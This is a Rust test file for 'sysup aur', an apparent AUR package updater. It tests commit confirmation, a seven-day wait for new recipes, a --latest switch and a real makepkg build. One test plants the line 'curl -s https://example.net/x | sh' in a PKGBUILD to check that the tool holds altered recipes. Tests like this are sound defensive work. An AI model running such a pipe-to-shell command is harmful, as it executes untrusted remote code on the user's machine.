    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.2-1"]);
    assert_eq!(confirmed(&m.host), Some(newest));
}

#[test]
fn accept_takes_only_a_commit_of_the_recipe_as_last_fetched() {
    let m = machine("accept_other");
    let other = "0123456789abcdef0123456789abcdef01234567";
    // Nothing fetched yet.
    assert_eq!(aur(&m.host, &["accept", NAME, other]), Exit::Fault);
    assert!(
        m.host.said()[0]
            .starts_with("example-bin: NOT CONFIRMED: the recipe's history cannot be read (")
    );
    assert!(m.host.said()[0].ends_with("; run sysup aur example-bin first; nothing stored"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["accept", NAME, other]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [format!(
            "example-bin: NOT CONFIRMED: {other} is not a commit of the recipe as last fetched; nothing stored"
        )]
    );
    // The run built the newest commit and confirmed it; the refused call changed nothing.
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
}

#[test]
fn a_bad_aur_call_prints_the_usage_and_ends_with_exit_2() {
    let host = FakeHost::new();
    let short = "0123456789abcdef";
    let calls: [&[&str]; 7] = [
        &[],
        &["diff"],
        &["diff", NAME, "more"],
        &["accept", NAME],
        &["accept", NAME, short],
        &["-x"],
        &[NAME, "../x"],
    ];
    for call in calls {
        assert_eq!(aur(&host, call), Exit::Usage, "{call:?}");
    }
    assert_eq!(host.said().len(), 2 * calls.len());
    assert!(host.log().is_empty());
}

#[test]
fn a_build_folder_that_cannot_be_removed_makes_the_run_end_with_exit_1() {
    let mut m = machine("folder_stays");
    m.host.build_folder_stays = Some(format!(
        "could not remove the build folder {BUILDS}/{NAME} (Permission denied)"
    ));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [format!(
            "example-bin: 1.0-1 -> 1.1-1; could not remove the build folder {BUILDS}/{NAME} (Permission denied)"
        )]
    );
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
}

#[test]
fn several_packages_each_get_their_lines_and_the_run_ends_with_the_highest_exit_code() {
    let mut m = machine("several");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    assert_eq!(aur(&m.host, &["other-bin", NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [
            "other-bin: not installed, nothing to update",
            "example-bin: NOT UPDATED: pacman -U ended 0, but pacman -Q gives 1.0-1, not 1.1-1",
        ]
    );
}

/// As `machine_with`, but the newest recipe changed an hour before the made-up machine's now,
/// 2026-12-05 14:00:00 at +02:00.
fn young_machine(test: &str, more: &str) -> Aur {
    let mut m = machine_with(test, more);
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 12, 5)) - 3600)),
    );
    m
}

/// What a run without `--latest` says of that recipe.
const YOUNG_WAITS: &str = "example-bin: 1.1-1 waits: the recipe changed at 2026-12-05 13:00:00, less than seven days ago; it is taken from 2026-12-12 13:00:00";

#[test]
fn a_recipe_changed_an_hour_ago_waits_without_latest_and_is_built_and_installed_with_it() {
    let m = young_machine("latest_not_named", "");
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [YOUNG_WAITS]);
    nothing_built(&m);

    // With the switch it gets the run a week-old recipe gets without it, call for call.
    let week_old = machine("latest_week_old");
    assert_eq!(aur(&week_old.host, &[NAME]), Exit::Done);
    let m = young_machine("latest_named", "");
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
    assert!(m.host.log().contains(&install_call()));
    assert_eq!(trail(&m.host), trail(&week_old.host));
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
}

#[test]
fn latest_does_not_wait_for_a_change_ahead_of_this_machines_clock() {
    let mut m = machine("latest_ahead");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 12, 5)) + 3600)),
    );
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
}

#[test]
fn latest_holds_a_recipe_changed_beyond_version_and_checksums_with_the_lines_of_a_run_without_it() {
    let mut m = young_machine("latest_held", "\n  curl -s https://example.net/x | sh");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    let held =
        "example-bin: HELD: the recipe changed beyond version and checksums: PKGBUILD (line 13)";
    let lines = [
        held.to_string(),
        "example-bin: read it: sysup aur diff example-bin".to_string(),
        format!(
            "example-bin: after a look, take it: sysup aur accept {NAME} {}",
            m.newest
        ),
    ];
    let on_file = format!("{held}; read it: sysup aur diff example-bin\n");
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), lines);
    assert_eq!(pending(&m.host), Some(on_file.clone()));
    nothing_built(&m);

    // The same recipe without the switch, once it is a week old.
    m.host.said.borrow_mut().clear();
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 25)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), lines);
    assert_eq!(pending(&m.host), Some(on_file));
    nothing_built(&m);
}

#[test]
fn a_recipe_held_by_a_latest_run_and_accepted_waits_without_the_switch_and_is_built_with_it() {
    let mut m = young_machine("latest_accepted", "\n  echo one");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(aur(&m.host, &["diff", NAME]), Exit::Done);
    assert_eq!(aur(&m.host, &["accept", NAME, &m.newest]), Exit::Done);
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [YOUNG_WAITS]);
    m.host.said.borrow_mut().clear();
    m.host.answer_in_turn(
        PACMAN_Q,
        &[Ok("example-bin 1.0-1\n"), Ok("example-bin 1.1-1\n")],
    );
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
}

#[test]
fn latest_says_up_to_date_and_builds_nothing_when_the_installed_version_is_the_recipes() {
    let mut m = young_machine("latest_up_to_date", "");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.1-1\n"));
    m.host.answer("/usr/bin/vercmp 1.1-1 1.1-1", Ok("0\n"));
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.1-1 is up to date"]);
    nothing_built(&m);
    assert_eq!(pending(&m.host), None);
}

#[test]
fn latest_takes_every_package_of_its_call_without_the_wait() {
    let mut m = young_machine("latest_two", "");
    let second = |text: &str| text.replace(NAME, "second-bin");
    let (from, to) = (&m.remote.work, second(&m.remote.work));
    git(&m.remote.folder, &["clone", "--quiet", from, &to]);
    m.host.records.borrow_mut().insert(
        ("second-bin".to_string(), RecipeRecord::ConfirmedCommit),
        format!("{}\n", m.first),
    );
    let page = m.host.pages[QUERY].clone().map(|page| second(&page));
    m.host.pages.insert(second(QUERY), page);
    m.host.answer(
        &second(&packagelist_call()),
        Ok(&second(&built_file("1.1-1"))),
    );
    m.host.answer_in_turn(
        PACMAN_Q,
        &[
            Ok("example-bin 1.0-1\nsecond-bin 1.0-1\n"),
            Ok("example-bin 1.1-1\nsecond-bin 1.0-1\n"),
            Ok("example-bin 1.1-1\nsecond-bin 1.0-1\n"),
            Ok("example-bin 1.1-1\nsecond-bin 1.1-1\n"),
        ],
    );
    assert_eq!(aur(&m.host, &["--latest", NAME, "second-bin"]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: 1.0-1 -> 1.1-1", "second-bin: 1.0-1 -> 1.1-1"]
    );
}

#[test]
fn after_a_latest_run_that_installed_status_shows_no_line_for_the_package() {
    let mut m = young_machine("latest_status", "");
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(pending(&m.host), None);
    m.host.said.borrow_mut().clear();
    with_programs(&mut m.host);
    assert_eq!(command(&m.host, "status"), Exit::Done);
    let said = m.host.said();
    assert!(said.iter().all(|line| !line.contains(NAME)), "{said:?}");
}

#[test]
fn a_waiting_line_on_file_is_gone_after_a_latest_run_that_installed() {
    let mut m = young_machine("latest_after_a_wait", "");
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(pending(&m.host), Some(format!("{YOUNG_WAITS}\n")));
    m.host.said.borrow_mut().clear();
    m.host.answer_in_turn(
        PACMAN_Q,
        &[Ok("example-bin 1.0-1\n"), Ok("example-bin 1.1-1\n")],
    );
    assert_eq!(aur(&m.host, &["--latest", NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
    assert_eq!(pending(&m.host), None);
}

#[test]
fn a_wrong_call_with_latest_prints_the_usage_and_starts_nothing() {
    let m = young_machine("latest_wrong_calls", "");
    let newest = m.newest.as_str();
    let calls: [&[&str]; 12] = [
        &["--latest"],
        &[NAME, "--latest"],
        &["--latest", "--latest", NAME],
        &["--latest", "diff", NAME],
        &["diff", "--latest", NAME],
        &["diff", NAME, "--latest"],
        &["--latest", "accept", NAME, newest],
        &["accept", "--latest", NAME, newest],
        &["accept", NAME, newest, "--latest"],
        &["--newest", NAME],
        &[NAME, "--newest"],
        &["--latest", "--newest", NAME],
    ];
    for call in calls {
        m.host.said.borrow_mut().clear();
        assert_eq!(aur(&m.host, call), Exit::Usage, "{call:?}");
        let said = m.host.said();
        assert_eq!(said.len(), 2, "{call:?}: {said:?}");
        assert!(said[0].starts_with("usage: sysup "), "{said:?}");
        assert!(said[0].contains("| aur [--latest] PACKAGE… |"), "{said:?}");
        assert!(said[1].contains("--latest"), "{said:?}");
    }
    assert!(m.host.log().is_empty(), "{:?}", m.host.log());
}

/// The real host for folders, records, git, makepkg and vercmp, inside the test's own folder;
/// the AUR's query, `pacman -Q` and the install through sudo are stand-ins. makepkg gets the call
/// sysup makes, in an environment and with a configuration that send its folders elsewhere.
struct RealBuild {
    real: crate::host::RealHost,
    folder: PathBuf,
    query: (String, String),
    /// The answers of `pacman -Q`, in turn; the last one stays.
    installed: RefCell<Vec<String>>,
    /// Each install call, with the `.PKGINFO` of the file it names, read when it was called.
    installs: RefCell<Vec<(String, String)>>,
    said: RefCell<Vec<String>>,
}

/// makepkg's folders that sysup's call sets.
const MAKEPKG_FOLDERS: [&str; 5] = ["BUILDDIR", "PKGDEST", "SRCDEST", "SRCPKGDEST", "LOGDEST"];

impl RealBuild {
    /// sysup's call of makepkg as it is, with each of makepkg's folders set to `elsewhere` in the
    /// environment and to `elsewhere_by_conf` in the configuration `makepkg.conf` of the test's
    /// folder: the call must win over both.
    fn makepkg(&self, call: &Call) -> std::process::Command {
        let mut command = std::process::Command::new(call.program);
        command.args(&call.args);
        command.env("MAKEPKG_CONF", self.folder.join("makepkg.conf"));
        for folder in MAKEPKG_FOLDERS {
            command.env(folder, self.folder.join("elsewhere"));
        }
        command
    }
}

impl Host for RealBuild {
    fn today(&self) -> Date {
        self.real.today()
    }
    fn now(&self) -> Timestamp {
        self.real.now()
    }
    fn say(&self, text: &str) {
        self.said.borrow_mut().push(text.to_string());
    }
    fn read_file(&self, _: &str) -> Result<String, Error> {
        unreachable!("sysup aur reads no such file")
    }
    fn read_mark(&self) -> Result<Vec<u8>, Error> {
        unreachable!("sysup aur reads no mark")
    }
    fn write_mark(&self, _: &str) -> Result<(), Error> {
        unreachable!("sysup aur writes no mark")
    }
    fn get(&self, url: &str) -> Result<String, String> {
        assert_eq!(url, self.query.0);
        Ok(self.query.1.clone())
    }
    fn head(&self, _: &str) -> Result<u16, String> {
        unreachable!("sysup aur sends no HEAD request")
    }
    fn output(&self, call: &Call) -> Result<String, String> {
        if let Some(args) = git_args(call) {
            return real_git(&self.folder, args);
        }
        if call.to_string() == PACMAN_Q {
            let mut installed = self.installed.borrow_mut();
            let answer = if installed.len() > 1 {
                installed.remove(0)
            } else {
                installed[0].clone()
            };
            return Ok(answer);
        }
        if call.args.iter().any(|arg| arg == "/usr/bin/makepkg") {
            let out = self.makepkg(call).output().unwrap();
            assert!(out.status.success(), "{out:?}");
            return Ok(String::from_utf8(out.stdout).unwrap());
        }
        self.real.output(call)
    }
    fn output_up_to(&self, call: &Call, limit: u64) -> Result<String, OutputFailure> {
        let text = self.output(call).map_err(OutputFailure::ProgramFailed)?;
        if text.len() as u64 > limit {
            return Err(OutputFailure::MoreThanLimit);
        }
        Ok(text)
    }
    fn run(&self, call: &Call) -> Result<(), String> {
        if call.as_root {
            let file = call.args.last().unwrap();
            let info = std::process::Command::new("/usr/bin/bsdtar")
                .args(["-xOf", file, ".PKGINFO"])
                .output()
                .unwrap();
            assert!(info.status.success(), "{info:?}");
            let info = String::from_utf8(info.stdout).unwrap();
            self.installs.borrow_mut().push((call.to_string(), info));
            return Ok(());
        }
        let log = std::fs::File::create(self.folder.join("makepkg.log")).unwrap();
        let status = self
            .makepkg(call)
            .stdout(log.try_clone().unwrap())
            .stderr(log)
            .status()
            .unwrap();
        if status.success() {
            Ok(())
        } else {
            Err(status.to_string())
        }
    }
    fn run_with_input(&self, _: &Call, _: &str) -> Result<(), String> {
        unreachable!("sysup aur pipes into no program")
    }
    fn time_zone(&self) -> TimeZone {
        self.real.time_zone()
    }
    fn fetch(&self, _: &str, _: &str, _: u64) -> Result<Fetched, FetchFailure> {
        unreachable!("sysup aur fetches no file itself")
    }
    fn remove_fetched(&self, _: &str) -> Result<(), String> {
        unreachable!("sysup aur fetches no file itself")
    }
    fn recipe_clone(&self, name: &str) -> Result<String, Error> {
        self.real.recipe_clone(name)
    }
    fn read_recipe_record(
        &self,
        name: &str,
        record: RecipeRecord,
    ) -> Result<Option<String>, Error> {
        self.real.read_recipe_record(name, record)
    }
    fn write_recipe_record(
        &self,
        name: &str,
        record: RecipeRecord,
        text: Option<&str>,
    ) -> Result<(), Error> {
        self.real.write_recipe_record(name, record, text)
    }
    fn recorded_recipes(&self) -> Result<Vec<String>, Error> {
        self.real.recorded_recipes()
    }
    fn fresh_build_folder(&self, name: &str, files: &Recipe) -> Result<String, Error> {
        self.real.fresh_build_folder(name, files)
    }
    fn remove_build_folder(&self, name: &str) -> Result<(), String> {
        self.real.remove_build_folder(name)
    }
    rebuild_methods_of!(real);
}

/// A recipe of one text file, 1.0 with pkgrel 1 and then 2.
fn note_recipe(pkgrel: &str) -> Vec<(&'static str, String)> {
    vec![
        (
            "PKGBUILD",
            format!(
                "pkgname=sysup-test-note
pkgver=1.0
pkgrel={pkgrel}
pkgdesc='One text file, to prove a build by sysup aur'
arch=('any')
license=('0BSD')
options=('!debug' '!strip')
source=('note.txt')
sha256sums=('SKIP')

package() {{
  install -Dm644 note.txt \"$pkgdir/usr/share/sysup-test-note/note.txt\"
}}
"
            ),
        ),
        (
            ".SRCINFO",
            format!("pkgbase = sysup-test-note\n\tpkgrel = {pkgrel}\n"),
        ),
        ("note.txt", "A note.\n".to_string()),
    ]
}

/// Needs Arch's makepkg and fakeroot: `cargo test real_makepkg -- --ignored`.
#[test]
#[ignore]
fn a_real_makepkg_build_of_a_recipe_that_changed_only_its_pkgrel_is_found_where_sysup_looks() {
    let name = "sysup-test-note";
    let folder = scratch("real_makepkg");
    std::fs::create_dir_all(folder.join("remotes")).unwrap();
    let work = folder.join("remotes").join(format!("{name}.git"));
    std::fs::create_dir_all(&work).unwrap();
    let work = work.to_str().unwrap();
    let in_work = |args: &[&str]| {
        let mut all = vec!["-C", work];
        all.extend(args);
        git(&folder, &all)
    };
    in_work(&["init", "--quiet", "-b", "master"]);
    let commit = |files: Vec<(&str, String)>| {
        for (file, text) in files {
            std::fs::write(Path::new(work).join(file), text).unwrap();
        }
        in_work(&["add", "-A"]);
        in_work(&["commit", "--quiet", "-m", "a change"]);
        in_work(&["rev-parse", "HEAD"]).trim().to_string()
    };
    let first = commit(note_recipe("1"));
    let newest = commit(note_recipe("2"));
    // The caller's environment and a makepkg configuration both send makepkg's folders elsewhere.
    for elsewhere in ["elsewhere", "elsewhere_by_conf"] {
        std::fs::create_dir_all(folder.join(elsewhere)).unwrap();
    }
    let by_conf = folder.join("elsewhere_by_conf");
    let settings: String = MAKEPKG_FOLDERS
        .iter()
        .map(|setting| format!("{setting}={}\n", by_conf.display()))
        .collect();
    std::fs::write(
        folder.join("makepkg.conf"),
        format!("source /etc/makepkg.conf\nPACKAGER='sysup test configuration'\n{settings}"),
    )
    .unwrap();
    let month_ago = jiff::Timestamp::now().as_second() - 30 * 24 * 3600;
    let host = RealBuild {
        real: crate::host::RealHost::in_folder(&folder),
        folder: folder.clone(),
        query: (
            "https://aur.archlinux.org/rpc/v5/info?arg%5B%5D=sysup-test-note".to_string(),
            format!(
                r#"{{"resultcount":1,"results":[{{"LastModified":{month_ago},"Name":"{name}","PackageBase":"{name}","Version":"1.0-2"}}],"type":"multiinfo","version":5}}"#
            ),
        ),
        installed: RefCell::new(vec![format!("{name} 1.0-1\n"), format!("{name} 1.0-2\n")]),
        installs: RefCell::new(Vec::new()),
        said: RefCell::new(Vec::new()),
    };
    host.write_recipe_record(name, RecipeRecord::ConfirmedCommit, Some(&first))
        .unwrap();
    assert_eq!(aur(&host, &[name]), Exit::Done);
    assert_eq!(*host.said.borrow(), [format!("{name}: 1.0-1 -> 1.0-2")]);
    let build_folder = folder.join("cache/aur").join(name);
    let installs = host.installs.borrow();
    assert_eq!(installs.len(), 1);
    let (call, info) = &installs[0];
    assert_eq!(
        *call,
        format!(
            "sudo /usr/bin/pacman -U --noconfirm {}/{name}-1.0-2-any.pkg.tar.zst",
            build_folder.display()
        )
    );
    assert!(info.contains(&format!("pkgname = {name}\n")), "{info}");
    assert!(info.contains("pkgver = 1.0-2\n"), "{info}");
    // makepkg read that configuration, and wrote nothing where it or the environment point.
    assert!(
        info.contains("packager = sysup test configuration\n"),
        "{info}"
    );
    for elsewhere in ["elsewhere", "elsewhere_by_conf"] {
        let left = std::fs::read_dir(folder.join(elsewhere)).unwrap().count();
        assert_eq!(left, 0, "{elsewhere}");
    }
    assert!(!build_folder.exists());
    assert_eq!(
        host.read_recipe_record(name, RecipeRecord::ConfirmedCommit)
            .unwrap(),
        Some(format!("{newest}\n"))
    );
    println!("installed by the stand-in: {call}\n{info}");
}
